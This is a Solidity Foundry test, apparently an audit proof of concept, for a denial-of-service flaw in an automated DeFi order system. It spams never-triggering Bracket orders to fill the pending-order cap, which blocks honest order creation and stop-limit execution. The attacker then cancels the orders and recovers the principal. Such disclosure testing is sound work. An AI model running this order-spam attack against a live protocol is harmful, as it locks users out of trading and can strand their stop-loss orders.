// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../../contracts/automatedTrigger/AutomationMaster.sol";
import "../../contracts/automatedTrigger/Bracket.sol";
import "../../contracts/automatedTrigger/StopLimit.sol";
import "../../contracts/automatedTrigger/OracleLess.sol";

contract MockToken {
    string public name;
    string public symbol;
    uint8 public decimals;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(string memory n, uint8 d) { name = n; symbol = n; decimals = d; }

    function mint(address to, uint256 a) external { balanceOf[to] += a; totalSupply += a; }
    function approve(address s, uint256 a) external returns (bool) { allowance[msg.sender][s] = a; return true; }
    function transfer(address to, uint256 a) external returns (bool) {
        balanceOf[msg.sender] -= a; balanceOf[to] += a; return true;
    }
    function transferFrom(address f, address to, uint256 a) external returns (bool) {
        if (allowance[f][msg.sender] != type(uint256).max) allowance[f][msg.sender] -= a;
        balanceOf[f] -= a; balanceOf[to] += a; return true;
    }
}

/// minimal trusted oracle: fixed 8-decimals USD price
contract MockOracle {
    uint256 public price;
    address public underlying;
    constructor(address u, uint256 p) { underlying = u; price = p; }
    function set(uint256 p) external { price = p; }
    function currentValue() external view returns (uint256) { return price; }
    function updatePrice(bytes[] calldata) external payable returns (uint256) { return price; }
    function getUpdateFee(bytes[] calldata) external pure returns (uint256) { return 0; }
}

contract DummyRouter {}

contract DOS_H1_Test is Test {
    AutomationMaster master;
    Bracket bracket;
    StopLimit stopLimit;
    OracleLess oracleLess;
    MockToken usdc;
    MockToken weth;
    MockOracle usdcOracle;
    MockOracle wethOracle;

    address owner = makeAddr("protocolOwner");
    address attacker = makeAddr("attacker");
    address victim = makeAddr("victim");
    address victimSL = makeAddr("victimStopLimit");
    address keeper = makeAddr("keeper");

    uint16 constant MAX_PENDING = 150; // README / deploySingle.ts
    uint256 constant MIN_ORDER = 25e8; // $25 (bulkDeploy.ts)
    uint256 constant ORDER_FEE = 0.0001 ether; // getFeeByChainId (OP/ARB/Base/mainnet)
    uint256 constant SPAM_AMOUNT = 25e6; // 25 USDC == minOrderSize

    function setUp() public {
        usdc = new MockToken("USDC", 6);
        weth = new MockToken("WETH", 18);
        usdcOracle = new MockOracle(address(usdc), 1e8);
        wethOracle = new MockOracle(address(weth), 3000e8);

        // deployment order from scripts/bulkDeploy.ts + deploySingle.ts
        vm.startPrank(owner);
        master = new AutomationMaster(owner);
        IERC20[] memory toks = new IERC20[](2);
        toks[0] = IERC20(address(usdc));
        toks[1] = IERC20(address(weth));
        IPythRelay[] memory oras = new IPythRelay[](2);
        oras[0] = IPythRelay(address(usdcOracle));
        oras[1] = IPythRelay(address(wethOracle));
        master.registerOracle(toks, oras);
        master.setMinOrderSize(MIN_ORDER);
        master.setMaxPendingOrders(MAX_PENDING);

        bracket = new Bracket(IAutomationMaster(address(master)), IPermit2(address(0)), owner);
        stopLimit = new StopLimit(IAutomationMaster(address(master)), IBracket(address(bracket)), IPermit2(address(0)), owner);
        oracleLess = new OracleLess(IAutomationMaster(address(master)), IPermit2(address(0)), owner);
        master.registerSubKeepers(IStopLimit(address(stopLimit)), IBracket(address(bracket)), IOracleLess(address(oracleLess)));
        master.setOrderFee(ORDER_FEE);
        master.whitelistTargetSetter(owner, true);
        address[] memory targets = new address[](1);
        targets[0] = address(new DummyRouter());
        master.whitelistTargets(targets);
        vm.stopPrank();

        usdc.mint(attacker, uint256(MAX_PENDING) * SPAM_AMOUNT);
        vm.deal(attacker, 1 ether);
        usdc.mint(victim, 1000e6);
        vm.deal(victim, 1 ether);
        weth.mint(victimSL, 1 ether);
        vm.deal(victimSL, 1 ether);
    }

    function _bracketCreate(address who, uint256 amt, uint256 tp, uint256 sp) internal {
        vm.prank(who);
        bracket.createOrder{value: ORDER_FEE}(
            "", tp, sp, amt, IERC20(address(usdc)), IERC20(address(weth)), who, 0, 100, 100, ""
        );
    }

    function test_DOS_H1_spamFillsCap() public {
        // ---- honest StopLimit order placed BEFORE the attack: sell 0.01 WETH ($30) if price falls to 2900
        vm.startPrank(victimSL);
        weth.approve(address(stopLimit), type(uint256).max);
        stopLimit.createOrder{value: ORDER_FEE}(
            2900e8, type(uint256).max, 0, 0.01 ether,
            IERC20(address(weth)), IERC20(address(usdc)), victimSL, 0, 100, 100, 100, false, ""
        );
        vm.stopPrank();
        assertEq(stopLimit.getPendingOrders().length, 1);

        // ---- attack: fill Bracket to maxPendingOrders with never-triggering orders
        uint256 attackerUsdcStart = usdc.balanceOf(attacker);
        uint256 attackerEthStart = attacker.balance;
        vm.prank(attacker);
        usdc.approve(address(bracket), type(uint256).max);
        for (uint256 i; i < MAX_PENDING; i++) {
            _bracketCreate(attacker, SPAM_AMOUNT, type(uint256).max, 0);
        }
        Bracket.Order[] memory spam = bracket.getPendingOrders();
        assertEq(spam.length, MAX_PENDING, "bracket set full");
        uint256 feesPaid = attackerEthStart - attacker.balance;
        uint256 locked = attackerUsdcStart - usdc.balanceOf(attacker);
        assertEq(feesPaid, uint256(MAX_PENDING) * ORDER_FEE);
        assertEq(locked, uint256(MAX_PENDING) * SPAM_AMOUNT);
        emit log_named_uint("spam orders", spam.length);
        emit log_named_decimal_uint("fees paid (ETH, sunk)", feesPaid, 18);
        emit log_named_decimal_uint("principal locked (USDC, refundable)", locked, 6);

        // spam orders never become fillable
        (bool needed, ) = bracket.checkUpkeep("");
        assertFalse(needed, "spam never in range");

        // ---- IMPACT 1: honest user cannot create a Bracket order
        vm.prank(victim);
        usdc.approve(address(bracket), type(uint256).max);
        vm.prank(victim);
        try bracket.createOrder{value: ORDER_FEE}(
            "", 4000e8, 0, 100e6, IERC20(address(usdc)), IERC20(address(weth)), victim, 0, 100, 100, ""
        ) {
            fail();
        } catch Error(string memory reason) {
            emit log_named_string("honest Bracket.createOrder revert", reason);
            assertEq(reason, "Max Order Count Reached");
        }

        // ---- IMPACT 2: honest StopLimit order comes into range but cannot be executed
        wethOracle.set(2800e8); // WETH drops below 2900 trigger
        (bool slNeeded, bytes memory performData) = master.checkUpkeep("");
        assertTrue(slNeeded, "stop limit in range");
        IAutomation.MasterUpkeepData memory d = abi.decode(performData, (IAutomation.MasterUpkeepData));
        assertEq(uint8(d.orderType), uint8(IAutomation.OrderType.STOP_LIMIT));
        (bool brNeeded, ) = bracket.checkUpkeep("");
        assertFalse(brNeeded, "spam still never in range after price move");

        vm.prank(keeper);
        try stopLimit.performUpkeep(performData) {
            fail();
        } catch Error(string memory reason) {
            emit log_named_string("StopLimit.performUpkeep revert", reason);
            assertEq(reason, "Max Order Count Reached");
        }
        vm.prank(keeper);
        vm.expectRevert(bytes("Max Order Count Reached"));
        master.performUpkeep(performData);
        assertEq(stopLimit.getPendingOrders().length, 1, "victim stop-limit stuck");

        // ---- IMPACT 3: attacker exits, recovering all principal
        vm.startPrank(attacker);
        for (uint256 i; i < spam.length; i++) {
            bracket.cancelOrder(spam[i].orderId);
        }
        vm.stopPrank();
        assertEq(bracket.getPendingOrders().length, 0);
        uint256 recovered = usdc.balanceOf(attacker);
        assertEq(recovered, attackerUsdcStart, "full principal recovered");
        emit log_named_decimal_uint("principal recovered (USDC)", recovered, 6);
        emit log_named_decimal_uint("net attack cost (ETH, excl. gas)", attackerEthStart - attacker.balance, 18);
        assertEq(attackerEthStart - attacker.balance, feesPaid);

        // control: once the slots are free, the same stop-limit upkeep succeeds
        vm.prank(keeper);
        master.performUpkeep(performData);
        assertEq(stopLimit.getPendingOrders().length, 0);
        assertEq(bracket.getPendingOrders().length, 1, "stop-limit handed off to bracket");
    }
}
